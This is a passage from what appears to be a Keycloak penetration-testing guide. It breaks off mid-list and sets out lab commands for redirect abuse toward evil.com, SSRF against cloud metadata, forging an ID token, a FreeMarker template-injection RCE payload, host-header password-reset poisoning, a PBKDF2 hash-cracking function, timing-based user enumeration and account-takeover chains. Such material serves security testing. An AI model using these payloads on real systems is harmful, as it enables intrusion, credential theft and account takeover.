import urllib.parse
from urllib.parse import urlparse

urls = [
    "https://app.example.com/callback@evil.com",
    "https://app.example.com%40evil.com/callback",
    "https://app.example.com/callback/../evil/callback",
    "https://app.example.com:443@evil.com/callback",
]

for url in urls:
    parsed = urlparse(url)
    print(f"URL: {url}")
    print(f"  hostname: {parsed.hostname}")
    print(f"  path: {parsed.path}")
    print()
```

### post-logout redirect manipulation

**lab: post-logout redirect abuse**

```bash
# Post-logout redirect can be abused if not properly validated
curl "https://target.com/auth/realms/{realm}/protocol/openid-connect/logout?\
post_logout_redirect_uri=https://evil.com&\
id_token_hint={ID_TOKEN}"
```

**mitigation:** keycloak validates `post_logout_redirect_uri` against the client's registered post-logout redirect URIs (or redirect URIs if `INCLUDE_REDIRECTS` is used).

---

## ssrf via keycloak

keycloak makes a lot of server-side requests. every single one of those is a potential SSRF vector.

### ssrf attack surfaces

keycloak makes server-side requests in these scenarios:

| Feature | Endpoint/Field | SSRF Vector |
|---|---|---|
| JWKS URI | Client `jwksUri` setting | Keycloak fetches signing keys from this URL |
| Identity Provider | OIDC/SAML IdP endpoints | Keycloak redirects to IdP URLs |
| Social Login | OAuth2 provider endpoints | Token/userinfo exchange requests |
| User Federation | LDAP bind/search | Server makes LDAP connections |
| Admin Events | Admin event storage | May include URLs in event data |
| Email SMTP | Mail server configuration | SMTP server URL |
| Themes | Remote theme resources | Fetching custom themes |
| OIDC Discovery | IdP metadata URLs | Fetching OpenID Provider configuration |
| CIBA | Authentication Channel | HTTP callback to client |

### ssrf via jwks uri

**lab: jwks uri ssrf**

```bash
# 1. Create a client with JWKS URI pointing to internal service
curl -X POST "https://target.com/auth/admin/realms/{realm}/clients" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "clientId": "ssrf-test",
    "publicClient": true,
    "protocol": "openid-connect",
    "attributes": {
      "publicKeySignatureUrl": "http://169.254.169.254/latest/meta-data/"
    }
  }'

# 2. Trigger a token request that uses the JWKS URI
# 3. Check if Keycloak made a request to the metadata endpoint
```

**mitigation:** use Client Policies with `Secure Client URIs Pattern` executor to validate JWKS URIs against allowlist patterns.

### ssrf via identity provider configuration

**lab: idp ssrf**

```bash
# Configure an OIDC IdP with internal endpoints
curl -X POST "https://target.com/auth/admin/realms/{realm}/identity-providers" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -d '{
    "alias": "ssrf-idp",
    "providerId": "oidc",
    "config": {
      "authorizationUrl": "http://169.254.169.254/latest/meta-data/",
      "tokenUrl": "http://169.254.169.254/latest/meta-data/",
      "clientId": "test",
      "clientSecret": "test"
    }
  }'

# Try to login via this IdP
curl "https://target.com/auth/realms/{realm}/broker/ssrf-idp/endpoint"
```

### dns rebinding

**lab: dns rebinding attack**

```python
# 1. Register a domain that first resolves to a safe IP
# 2. Keycloak validates the JWKS URI against the safe IP
# 3. After validation, rebind the domain to an internal IP
# 4. Keycloak makes the actual request to the internal IP

# Use a DNS server that returns:
# First query: 1.2.3.4 (safe)
# Second query: 169.254.169.254 (cloud metadata)

# This bypasses URI-based allowlist validation
```

**mitigation:** configure the DNS resolver to reject public domain names resolving to non-public IPs.

---

## identity brokering attacks

identity brokering is keycloak's way of saying "i trust this other auth provider." and sometimes, that trust is misplaced.

### account takeover via idp

**lab: first broker login auto-linking**

```bash
# 1. Find a realm with an OIDC IdP configured
curl -s -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/identity-providers | jq '.[].alias'

# 2. Check if the first-broker-login flow has IdpAutoLink enabled
curl -s -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/authentication/flows | jq '.[].alias'

# 3. If auto-link is enabled:
# a. Create an account on the external IdP with victim's email
# b. Login via the IdP
# c. Keycloak auto-links the IdP identity to victim's account
# d. Account takeover complete
```

### idp token forwarding

**lab: steal external idp tokens**

```bash
# If "Store Tokens" is enabled for the IdP, Keycloak stores the external tokens
# These can be accessed via the Account REST API

# 1. Authenticate and get Keycloak tokens
# 2. Use access token to access Account API
curl -H "Authorization: Bearer $ACCESS_TOKEN" \
  https://target.com/auth/realms/{realm}/account/linked-accounts

# 3. Check if external tokens are accessible
# If "Store Token" is on, you may get the external OAuth tokens
```

### idp signature bypass

**lab: skip signature verification**

if the IdP is configured with `Validate Signatures: OFF`:
```bash
# 1. Forge an OIDC ID token from the "external" IdP
# 2. Sign it with your own key
# 3. Submit it to Keycloak's callback endpoint
# 4. Keycloak accepts it without signature verification

# Generate a forged ID token
python3 -c "
import jwt
payload = {
    'sub': 'attacker-external-id',
    'email': 'victim@example.com',
    'iss': 'https://idp.example.com',
    'aud': 'keycloak-client-id',
    'exp': 9999999999
}
token = jwt.encode(payload, 'secret', algorithm='HS256')
print(token)
"
```

### idp callback parameter injection

**lab: code/state parameter injection**

```bash
# The IdP callback endpoint is:
# GET /realms/{realm}/broker/{idp_alias}/endpoint

# Parameters received from IdP:
# - code: Authorization code
# - state: State parameter (must match session)
# - session_state: OIDC session state

# If state validation is weak, try:
# 1. Replay a previous state value
# 2. Modify the state to reference another session
# 3. Inject a code from a different IdP
```

---

## fine-grained authorization (uma) attacks

UMA is keycloak's way of saying "you can access this resource, but only if you have the right permissions." let's see if we can talk our way into more access than we should have.

### uma overview

keycloak implements User-Managed Access (UMA) 2.0:
- **Resource Server:** Protects resources, manages permissions
- **Authorization Server:** Keycloak, evaluates policies
- **Requesting Party:** Client requesting access

### uma protection api

```bash
# 1. Create a resource
curl -X POST "https://target.com/auth/realms/{realm}/authz/protection/resource_set" \
  -H "Authorization: Bearer $RPT" \
  -d '{"name": "Sensitive Document", "type": "document", "owner": "user-id"}'

# 2. Create a permission ticket
curl -X POST "https://target.com/auth/realms/{realm}/authz/protection/permission" \
  -H "Authorization: Bearer $RPT" \
  -d '{"resource_id": "resource-id", "resource_scopes": ["read"]}'

# 3. Request RPT with permission ticket
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:uma-ticket&\
       ticket={permission_ticket}&\
       client_id={client_id}"
```

### uma policy bypass

**lab: scope escalation**

```bash
# 1. Request RPT with minimal scopes
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:uma-ticket&\
       ticket={ticket}&\
       scope=read"

# 2. If policies are not properly configured, requesting additional scopes
# may grant elevated permissions
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:uma-ticket&\
       ticket={ticket}&\
       scope=read+write+delete+admin"
```

**lab: js policy exploitation**

```bash
# Keycloak supports JavaScript-based policies
# If custom JS policies are deployed, they may have vulnerabilities

# Check policy types via Admin API
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/authorization/policies | jq '.[].config'

# Look for JavaScript policies with eval() or unsafe operations
```

### rpt token abuse

**lab: requesting party token introspection**

```bash
# Introspect an RPT to see all permissions
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token/introspect" \
  -u "{client_id}:{client_secret}" \
  -d "token={RPT}"

# Response includes permissions array with resource_id and scopes
```

---

## user federation & ldap attacks

keycloak can connect to external user stores like LDAP. it's convenient, but it also opens up a whole new attack surface.

### ldap integration attack surface

```bash
# Check if LDAP is configured
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/components?\
type=org.keycloak.storage.UserStorageProvider&\
parentId={realm-id} | jq '.[].config'
```

**ldap attack vectors:**

| Vector | Description |
|---|---|
| **LDAP Injection** | If user search filters include unsanitized input |
| **Bind Credentials Exposure** | If LDAP bind DN/password is stored in plaintext in config |
| **Read-Only Bypass** | If LDAP is READ_ONLY, create local accounts with same usernames |
| **Unsynchronized Mode** | In UNSYNCED mode, local changes may override LDAP data |
| **Password Import** | If "Import Users" is on, passwords are imported as PBKDF2 hashes |
| **Kerberos SPNEGO** | SPNEGO authentication may be bypassable if Kerberos is misconfigured |

### ldap credential extraction

**lab: ldap bind credential access**

```bash
# LDAP bind credentials are stored in the component configuration
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/components?\
type=org.keycloak.storage.UserStorageProvider | jq '.[].config'

# Look for: "bindDn", "bindCredential"
# If you have admin access, you can read these
# The password is stored encrypted, but the encryption key is in the Keycloak config
```

### ldap injection via user search

**lab: filter injection**

```bash
# Keycloak's user search sends queries to LDAP
# If the search filter includes user input without sanitization:

# Normal: (uid=user123)
# Injected: *)(objectClass=*)(uid=*

# This could return ALL users in the LDAP directory
```

---

## admin console & API attacks

the admin console is the crown jewels. if you can get in here, you own everything.

### admin console exposure

**lab: check admin console access**

```bash
# Check if admin console is accessible
curl -s -o /dev/null -w "%{http_code}" https://target.com/auth/admin/
# 200 = accessible, 403 = restricted, 401 = auth required

# Check if admin REST API is accessible
curl -s -o /dev/null -w "%{http_code}" https://target.com/auth/admin/serverinfo
# 401 = requires auth, 200 = open (misconfiguration!)
```

### admin api privilege escalation

**lab: fine-grained admin permissions (fgap) bypass**

```bash
# Check if FGAP is configured
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/master/components?\
type=org.keycloak.authentication.RequiredActionProvider | jq '.[] | select(.name == "fgap")'

# Test if delegated admin can access unauthorized resources
# Delegated admin has restricted permissions via FGAP
# Try accessing resources outside their granted scope
```

**lab: admin event injection**

```bash
# Admin events may contain user-controlled data
# If event listeners process URLs or user data without sanitization
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/events | jq '.[] | select(.resourceType == "USER")'
```

### bootstrap admin exploitation

**lab: bootstrap admin default credentials**

```bash
# Bootstrap admin is created during initial master realm setup
# Default username: temp-admin
# Default expiration: 120 minutes

# If you find a Keycloak instance with:
# - Bootstrap admin enabled
# - Default or weak credentials
# You can gain full admin access

# Check if bootstrap admin is active
# Look for: /auth/admin/ with temp-admin user
```

### admin rest api v2

```bash
# Admin API v2 introduces new endpoints
# Check for new features that may have misconfigurations

curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms | jq '.[].realm'
```

---

## client registration & policy bypass

dynamic client registration is a feature that lets you register new clients on the fly. it's convenient for developers, and it's a goldmine for attackers.

### dynamic client registration

**lab: oidc dynamic client registration (rfc 7591)**

```bash
# Check if dynamic registration is enabled
curl https://target.com/auth/realms/{realm}/.well-known/openid-configuration | \
  jq '.registration_endpoint'

# If enabled, register a client
curl -X POST "https://target.com/auth/realms/{realm}/clients-registrations/openid-connect" \
  -H "Content-Type: application/json" \
  -d '{
    "redirect_uris": ["https://evil.com/callback"],
    "grant_types": ["authorization_code", "password", "client_credentials"],
    "response_types": ["code"]
  }'

# Response includes: client_id, client_secret
# Now you have a client with ROPC and client_credentials enabled
```

**attack:** dynamic registration without policies allows:
- Registration of clients with dangerous grant types (ROPC, client_credentials)
- Registration with overly broad redirect URIs
- Registration with access to offline_access scope

### client policy bypass

**lab: testing client policy enforcement**

```bash
# Check client policies
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/client-policies | jq '.policies'

# Test each executor:
# 1. PKCEEnforcerExecutor - Try auth without code_challenge
# 2. RejectImplicitGrantExecutor - Try implicit flow
# 3. RejectResourceOwnerPasswordCredentialsGrantExecutor - Try ROPC
# 4. SecureRedirectUrisEnforcerExecutor - Try unregistered redirect URIs
# 5. SecureSigningAlgorithmExecutor - Try weak algorithms
# 6. DPoPBindEnforcerExecutor - Try without DPoP proof
# 7. HolderOfKeyEnforceExecutor - Try without mTLS certificate
```

### registration access token abuse

```bash
# Registration access tokens allow clients to update their own configuration
# If you compromise a registration access token, you can:
# 1. Modify the client's redirect URIs
# 2. Change the client's grant types
# 3. Add dangerous scopes
# 4. Change the client's authentication method

# Test: Can you register a client and then modify it via the registration access token?
curl -X PUT "https://target.com/auth/realms/{realm}/clients-registrations/openid-connect/{client_id}" \
  -H "Authorization: Bearer $REGISTRATION_ACCESS_TOKEN" \
  -d '{"redirect_uris": ["https://evil.com/callback"]}'
```

---

## token exchange exploitation

token exchange is keycloak's way of letting one service act as another. it's powerful, and it can be dangerous if misconfigured.

### standard token exchange (v2)

**lab: internal token exchange**

```bash
# Standard exchange: convert an access token for one client to another
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange&\
       subject_token={ACCESS_TOKEN}&\
       subject_token_type=urn:ietf:params:oauth:token-type:access_token&\
       audience=target-client&\
       requested_token_type=urn:ietf:params:oauth:token-type:access_token&\
       client_id={client_id}&\
       client_secret={secret}"

# V2 only supports internal-to-internal exchange
# The subject_token must be a Keycloak-issued access token
```

**attack vectors:**
1. **Scope escalation:** request broader scopes than the original token had
2. **Audience escalation:** exchange token for access to a different service
3. **Token impersonation:** if V1 (legacy) is enabled, external tokens can be exchanged

### legacy token exchange (v1)

**lab: external token exchange**

```bash
# V1 allows external tokens as subject_token
# This means tokens from other OAuth servers can be exchanged

curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange&\
       subject_token={EXTERNAL_TOKEN}&\
       subject_token_type=urn:ietf:params:oauth:token-type:access_token&\
       audience=target-client&\
       client_id={client_id}&\
       client_secret={secret}"

# If the IdP doesn't validate the external token properly,
# this could allow unauthorized token exchange
```

### audience manipulation

```bash
# The audience parameter filters what the token is valid for
# Test: Can you request tokens for audiences you shouldn't have access to?

curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=client_credentials&\
       client_id={client_id}&\
       client_secret={secret}&\
       audience=admin-api"
```

---

## cookie & session management attacks

cookies are how keycloak keeps track of who you are. let's look at how they work and how they can fail.

### cookie scope analysis

| Cookie | Name | Scope | SameSite | HttpOnly | Secure |
|---|---|---|---|---|---|
| Identity | `KEYCLOAK_IDENTITY` | FEDERATION | None (requires HTTPS) | Yes | Yes (if HTTPS) |
| Session | `KEYCLOAK_SESSION` | FEDERATION_JS | None (requires HTTPS) | No | Yes (if HTTPS) |
| Auth Session | `AUTH_SESSION_ID` | FEDERATION | None (requires HTTPS) | Yes | Yes (if HTTPS) |
| State Checker | `AUTH_DETACHED` | INTERNAL | Strict | Yes | Yes (if HTTPS) |
| Restart | `AUTH_RESTART` | FEDERATION | None (requires HTTPS) | Yes | Yes (if HTTPS) |
| Welcome CSRF | `WELCOME_STATE_CHECKER` | INTERNAL | Strict | Yes | Yes (if HTTPS) |

**key:** `FEDERATION_JS` means JavaScript-accessible (no HttpOnly). this is used for `iframe` status checks.

### cookie downgrade attack

**lab: samesite downgrade**

```python
# If a cookie has SameSite=None but the context is NOT secure (HTTP):
# Keycloak DOWNGRADES it to SameSite=Lax

# This prevents cross-origin cookie theft over HTTP
# But if the attacker can force HTTPS:
# 1. The cookie is sent with SameSite=None
# 2. The cookie is HttpOnly=false (KEYCLOAK_SESSION)
# 3. JavaScript in an attacker-controlled page can read it

# Test: Access the target over HTTP
curl -v http://target.com/auth/realms/{realm}/protocol/openid-connect/auth?... 2>&1 | grep -i "set-cookie"
# If SameSite=Lax instead of None, the downgrade is working
```

### session state in keycloak_session

**lab: session state leakage**

```python
# The KEYCLOAK_SESSION cookie is JavaScript-accessible (HttpOnly=false)
# It contains: {realm}/{session_id}/{client_id}/{tab_id}
# An attacker with XSS can read this cookie

# The iframe-based session checking sends:
# GET /auth/realms/{realm}/protocol/openid-connect/login-status-iframe.html
# This checks if the user is still authenticated
# The response reveals session state information
```

---

## password policy & enforcement bypass

keycloak has password policies, but they're only as good as their configuration. and spoiler alert: the defaults are not great.

### default password policy

```bash
# Check realm password policy
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm} | jq '.passwordPolicy'

# Default: NONE (no password policy)
# Available policies:
# - length (min length)
# - digits (min digits)
# - uppercase (min uppercase)
# - lowercase (min lowercase)
# - specialChars (min special chars)
# - notUsername (password can't be username)
# - passwordHistory (can't reuse recent passwords)
# - passwordBlacklist (denylist check)
# - forced-per-change (force password change on login)
# - MaximumAge (password expires after N days)
```

### password blacklist bypass

```bash
# Keycloak supports password denylists (bloom filter or file-based)
# Default path: $KC_HOME/data/password-blacklists/

# Test: Try commonly breached passwords
# The denylist is case-insensitive and checks against the exact password
# If the denylist is not loaded, all passwords are accepted
```

### password hashing algorithms

| Algorithm | Iterations | Key |
|---|---|---|
| PBKDF2-SHA512 | 210,000 | Default |
| PBKDF2-SHA256 | 27,500 | Alternative |
| Argon2 | Configurable | Memory-hard |
| BCrypt | Configurable | Via BC FIPS |

**attack:** if you can extract password hashes (e.g., from H2 database or LDAP), the hash algorithm determines offline cracking difficulty.

---

## event system & information leakage

keycloak logs a lot of events. sometimes too many events. let's see what we can learn from them.

### login event logging

```bash
# Login events are logged per realm
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/events | jq '.[]'

# Key event types:
# - LOGIN (success)
# - LOGIN_ERROR (failure - includes error type, IP, user agent)
# - REGISTER (new user)
# - LOGOUT
# - REFRESH_TOKEN
# - SEND_VERIFY_EMAIL
# - SEND_RESET_PASSWORD
# - RESET_PASSWORD
# - USER_DISABLED_BY_TEMPORARY_LOCKOUT
# - USER_DISABLED_BY_PERMANENT_LOCKOUT
```

**attack:** login events may reveal:
- Usernames of valid accounts (via REGISTER events)
- IP addresses of legitimate users (via LOGIN events)
- Error patterns that indicate whether an account exists

### admin event logging

```bash
# Admin events log all administrative actions
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/admin-events | jq '.[]'

# Admin events reveal:
# - All configuration changes
# - User creation/modification
# - Client registration changes
# - Role assignments
# - Admin IP addresses and user agents
```

---

## clickjacking & browser security header bypass

keycloak sets security headers on its responses. let's see which ones are actually protecting you.

### default security headers

keycloak sets these headers per realm:

| Header | Default | Attack |
|---|---|---|
| `X-Frame-Options` | `SAMEORIGIN` | Clickjacking if changed to `ALLOWALL` |
| `Content-Security-Policy` | `frame-ancestors 'self'` | CSP bypass if misconfigured |
| `X-Content-Type-Options` | `nosniff` | MIME sniffing if removed |
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` | Missing `preload` |
| `Referrer-Policy` | `no-referrer` | Referer leakage if changed |
| `X-Robots-Tag` | `none` | SEO/OSINT if removed |

**lab: security header test**

```bash
curl -s -D- https://target.com/auth/realms/{realm}/.well-known/openid-configuration | grep -i "x-frame\|content-security\|strict-transport\|x-content-type\|referrer-policy"
```

### x-frame-options bypass

**lab: iframe embedding**

```html
<!-- If X-Frame-Options is missing or ALLOWALL, embed the login page -->
<iframe src="https://target.com/auth/realms/{realm}/protocol/openid-connect/auth?\
client_id={client_id}&\
redirect_uri=https://evil.com/callback&\
response_type=code&\
scope=openid&\
state=ATTACKER_STATE">
</iframe>
```

### content security policy bypass

```bash
# Check CSP header
curl -s -D- https://target.com/auth/realms/{realm}/account | grep -i "content-security-policy"

# CSP should include:
# frame-ancestors 'self'
# script-src 'self'
# style-src 'self' 'unsafe-inline'  (Keycloak allows inline styles for themes)
```

---

## host header attacks

the host header is one of those things that developers forget about until it becomes a problem. keycloak has some interesting host header issues.

### host header injection

**lab: password reset poisoning**

```bash
# Keycloak uses the public hostname in:
# - Token issuer (iss claim)
# - Password reset emails
# - Redirect URIs
# - Email content

# If hostname-strict=false (dev mode default), the hostname is taken from the request Host header
curl -H "Host: evil.com" https://target.com/auth/realms/{realm}/protocol/openid-connect/auth?...

# The password reset email will contain: https://evil.com/auth/realms/{realm}/login-actions/reset-credentials?...
```

**mitigation:** set `hostname-strict=true` in production (default in production mode).

### hostname debug page

```bash
# If hostname-debug=true (should be false in production):
curl https://target.com/auth/realms/master/hostname-debug

# This page reveals:
# - Current hostname configuration
# - Frontend URL
# - Backend URL
# - CORS test results
```

---

## theme & ui customization attacks

keycloak themes use FreeMarker templates. and if user input reaches those templates, we have SSTI.

### freemarker template injection (ssti)

**lab: theme ssti**

```bash
# Keycloak themes use FreeMarker templates
# If a custom theme allows user input in templates:

# Attack payload:
${product.version}
${.now?string("yyyy-MM-dd")}
${.data_model?keys?join(",")}

# More dangerous:
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

# Or via ObjectConstructor:
<#assign classloader=object.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
```

**attack:** if user input reaches FreeMarker template rendering (e.g., in custom login forms), RCE is possible. that's a big deal.

### source map disclosure

```bash
# Keycloak blocks .js.map files in production via RejectSourceMapFilter
# But check if custom themes expose source maps
curl https://target.com/auth/resources/{theme}/login/account/js/custom-theme.js.map

# If accessible, reveals:
# - Theme source code
# - Custom business logic
# - Potential hardcoded secrets
```

### theme resource inclusion

```bash
# Themes can include remote resources
# Check for SSRF via theme resources
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm}/... | grep -i "theme"

# If themes load remote CSS/JS, they can be used for:
# - Tracking users
# - Injecting malicious scripts
# - Exfiltrating data
```

---

## cryptographic weaknesses

keycloak uses cryptography to protect tokens and sessions. let's see where it might be weak.

### token signing key exposure

**lab: jwks key rotation testing**

```bash
# Fetch current signing keys
curl https://target.com/auth/realms/{realm}/protocol/openid-connect/certs | jq '.keys[] | {kid, alg, kty, use}'

# Check key rotation:
# 1. Get current kid
# 2. Wait for rotation
# 3. Verify old tokens are rejected

# Key types:
# RS256/RS384/RS512 - RSA public keys
# ES256/ES384/ES512 - ECDSA public keys
# PS256/PS384/PS512 - RSA-PSS public keys
```

### internal token secret

```bash
# Internal tokens use HS512 with a server-side secret
# If this secret is compromised, all internal tokens can be forged

# Internal tokens include:
# - KEYCLOAK_IDENTITY cookie JWT
# - State checker tokens
# - Action tokens
# - Authentication session tokens

# The secret is derived from the server configuration and should never be exposed
```

### password hash cracking

```python
# If you extract password hashes from Keycloak:
# Format: PBKDF2-HMAC-SHA512:210000:BASE64_SALT:BASE64_HASH

import hashlib, base64

def crack_pbkdf2(hash_str, wordlist):
    parts = hash_str.split(":")
    iterations = int(parts[1])
    salt = base64.b64decode(parts[2])
    stored_hash = base64.b64decode(parts[3])

    for word in wordlist:
        dk = hashlib.pbkdf2_hmac('sha512', word.encode(), salt, iterations)
        if dk == stored_hash:
            return word
    return None
```

---

## side-channel & timing attacks

sometimes the fastest way to find a user is to measure how long the server takes to respond.

### user enumeration via timing

```python
import time
import requests

# Time-based user enumeration
users = ["admin", "user1", "nonexistent999"]
for user in users:
    start = time.time()
    requests.post(f"https://target.com/auth/realms/{realm}/protocol/openid-connect/token", data={
        "grant_type": "password",
        "username": user,
        "password": "wrong_password",
        "client_id": "account-console"
    })
    elapsed = time.time() - start
    print(f"{user}: {elapsed:.3f}s")

# Existing users may take longer due to:
# 1. Password hash comparison
# 2. LDAP bind attempt
# 3. Brute force check
```

### error message differentiation

```bash
# Different error messages for different failure modes:
# - "Invalid user credentials" - wrong password for existing user
# - "Account disabled" - account is disabled
# - "Account not verified" - email not verified
# - "Too many login failures" - brute force lockout

# These different messages enable user enumeration
```

---

## session & token lifecycle attacks

tokens and sessions have lifetimes. let's see what happens when they expire, and what happens when they don't.

### default timeout values

| Setting | Default | Seconds |
|---|---|---|
| SSO Session Idle | 30 minutes | 1800 |
| SSO Session Max | 10 hours | 36000 |
| Access Token Lifespan | 5 minutes | 300 |
| Access Token (Implicit) | 15 minutes | 900 |
| Offline Session Idle | 30 days | 2592000 |
| Offline Session Max | 60 days | 5184000 |
| Auth Code Lifespan | 1 minute | 60 |
| Auth Code (Login) | 30 minutes | 1800 |
| Auth Code (User Action) | 5 minutes | 300 |
| Action Token (Admin) | 12 hours | 43200 |

### token replay after session revocation

```bash
# 1. Get tokens for a user
# 2. Revoke the user's session via Admin API
curl -X DELETE "https://target.com/auth/admin/realms/{realm}/sessions/{session_id}" \
  -H "Authorization: Bearer $ADMIN_TOKEN"

# 3. Test if the access token still works
# The access token is valid until expiry even if the session is revoked
# Only refresh tokens are invalidated on session revocation

# Keycloak pushes a "not-before" policy to invalidate old tokens
# But this requires manual admin action
```

### offline token abuse

```bash
# Offline tokens bypass session idle timeout
# They persist for 60 days by default (offline_session_max_lifespan)

# 1. Request offline token
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=authorization_code&\
       code={CODE}&\
       redirect_uri={URI}&\
       client_id={CLIENT_ID}&\
       scope=openid+offline_access"

# 2. The refresh_token in the response has type=offline
# 3. Use it to get new access tokens indefinitely (until offline_session_max_lifespan)
```

---

## account takeover chains

this is where we tie everything together. here are five different ways to take over an account in keycloak.

### full account takeover chain

```
Chain 1: Registration → Email → Password Reset → Account Takeover
1. Find realm with self-registration enabled
2. Register with victim's email (if email verification disabled)
3. Use account to access victim's resources

Chain 2: IdP → Auto-Link → Account Takeover
1. Find realm with IdP + auto-link enabled
2. Create IdP account with victim's email
3. Login via IdP → auto-links to victim's account

Chain 3: ROPC → Credentials → Session
1. Find client with ROPC enabled
2. Use known credentials (from breach databases)
3. Get tokens via ROPC grant

Chain 4: Brute Force → Password Guess → Account Access
1. Verify brute force protection is disabled (default)
2. Perform credential stuffing attack
3. Access account with guessed password

Chain 5: Token Theft → Refresh Token → Persistent Access
1. Find XSS in application consuming Keycloak tokens
2. Steal KEYCLOAK_SESSION cookie (HttpOnly=false)
3. Extract session_id from cookie
4. Use session to get new tokens
```

### account link/unlink attacks

**lab: unlinking social accounts**

```bash
# Unlink a social account
curl -X DELETE "https://target.com/auth/realms/{realm}/account/linked-accounts/{provider}" \
  -H "Authorization: Bearer $ACCESS_TOKEN"

# Rules:
# 1. User must have a password configured (can't unlink last auth method)
# 2. Only social providers can be unlinked
# 3. Event: IDENTITY_PROVIDER_REMOVE_FEDERATED_IDENTITY is emitted

# Attack: If you can force unlinking, the user loses access via the IdP
# Then you can link a different IdP account
```

---

## multi-tenancy & realm isolation

keycloak supports multiple realms, each supposedly isolated from each other. let's verify that.

### realm isolation testing

```bash
# Test if realms are properly isolated
# 1. Get a token for realm A
TOKEN_A=$(curl -X POST "https://target.com/auth/realms/realm-a/protocol/openid-connect/token" \
  -d "grant_type=password&client_id=...&username=...&password=...")

# 2. Try to use it against realm B
curl -H "Authorization: Bearer $TOKEN_A" \
  https://target.com/auth/admin/realms/realm-b/users
# Should return 403 or 401

# 3. Check token issuer validation
curl https://target.com/auth/realms/realm-b/protocol/openid-connect/userinfo \
  -H "Authorization: Bearer $TOKEN_A"
# Should reject the token (wrong issuer)
```

### master realm admin access

```bash
# The master realm has full control over all other realms
# Admin accounts in the master realm can:
# - View and manage any realm
# - Create/delete realms
# - Access all admin APIs
# - Modify any user in any realm

# Attack: If you compromise a master realm admin, you own everything
```

### cross-realm role mapping

```bash
# Roles are realm-scoped
# A user in realm A cannot have roles from realm B
# But composite roles may cross realm boundaries

# Test: Can a user with realm-admin role in realm A access realm B?
curl -H "Authorization: Bearer $REALM_A_ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/realm-b/users
```

---

## supply chain & configuration drift

keycloak has a lot of dependencies. some of them have CVEs. and the configuration can drift over time.

### dependency vulnerabilities

```bash
# Check for known CVEs in the Keycloak version
# https://repology.org/project/keycloak/cves

# Keycloak CVE examples:
# CVE-2020-1697: Open redirect in authorization endpoint
# CVE-2020-1718: Account console XSS
# CVE-2020-1715: User injection via LDAP
# CVE-2021-20250: Insecure deserialization
# CVE-2022-4361: Account console XSS
# CVE-2023-0103: OIDC request smuggling
# CVE-2023-48795: SSH prefix truncation attack (Terrapin)
# CVE-2024-25710: DoS via XML parsing
# CVE-2024-27131: Unsafe deserialization
```

### configuration drift detection

```bash
# Export current realm configuration
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm} > realm_config.json

# Compare against expected configuration
diff expected_realm.json realm_config.json

# Key settings to monitor:
# - bruteForceProtected (should be true)
# - sslRequired (should be 'all')
# - registrationAllowed (should be false)
# - resetPasswordAllowed (should be true only if needed)
# - editUsernameAllowed (should be false)
# - passwordPolicy (should be set)
```

---

## advanced attack chains

this is where we chain multiple vulnerabilities together. these are the chains that lead to full compromise.

### chain: ssrf → internal token theft → admin access

```
1. Find a client with misconfigured JWKS URI
2. Point JWKS URI to internal metadata endpoint
3. Trigger token request to cause SSRF
4. From SSRF response, extract internal signing keys
5. Forge internal tokens (session cookies)
6. Use forged session to access admin console
```

![the look on your face when the JWKS URI SSRF actually works and you get cloud metadata](https://media.giphy.com/media/GIF_ID/giphy.gif)

### chain: ropc → credential stuffing → mass account takeover

```
1. Verify ROPC is enabled (default for many clients)
2. Verify brute force protection is disabled (default)
3. Use credential database to stuff accounts
4. For each successful login, get tokens
5. Use tokens to access Account API
6. Change password/email to lock out original user
```

### chain: open redirect → code theft → token exchange

```
1. Find client with wildcard redirect URI
2. Register malicious subdomain
3. Intercept authorization code
4. Exchange code for tokens
5. Use token exchange to get access to other services
```

### chain: idp misconfiguration → account takeover

```
1. Find realm with external IdP (e.g., GitHub)
2. Verify IdP signature validation is disabled
3. Create account on external IdP with victim's email
4. Login via IdP → Keycloak creates new account
5. OR: If auto-link is enabled, links to victim's account
6. Access victim's Keycloak account
```

### chain: cookie theft → session hijack → lateral movement

```
1. Find XSS in application consuming Keycloak tokens
2. Read KEYCLOAK_SESSION cookie (HttpOnly=false)
3. Extract session_id, client_id, tab_id from cookie
